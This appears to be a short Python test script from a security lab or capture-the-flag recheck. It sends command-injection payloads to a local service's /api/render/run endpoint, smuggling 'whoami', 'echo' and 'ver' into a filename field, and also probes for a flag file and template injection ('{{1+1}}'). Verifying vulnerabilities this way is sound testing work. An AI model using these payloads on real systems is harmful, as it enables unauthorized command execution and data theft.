# -*- coding: utf-8 -*-
"""#726 复核2: 注入 payload 变体 + 差分判据 + L5 端点是否存在"""
import json, urllib.request

BASE = "http://127.0.0.1:8890"

def req(method, path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data,
                               headers={"Content-Type": "application/json"}, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

cases = [
    ("clean-rem",   'x" & whoami & rem "'),
    ("clean-echo",  'x" & echo R726_INJECTED & rem "'),
    ("baseline",    "logo.txt"),
    ("baseline-noinj-flagfile", "secret\\flag.txt"),
    ("cmd-abs",     'x" & ver & rem "'),
]
for name, fn in cases:
    st, b = req("POST", "/api/render/run", {"filename": fn})
    try:
        j = json.loads(b)
        print(f"{name:26s} {st} exit={j.get('exit')} out={j.get('stdout','').strip()!r} flag={'flag' in j}")
    except Exception:
        print(name, st, b[:200])

for path, body in [("/api/import", {"xml": "x"}), ("/api/render/template", {"template": "{{1+1}}"})]:
    st, b = req("POST", path, body)
    print("L5-endpoint", path, st, b[:120].replace("\n", " "))
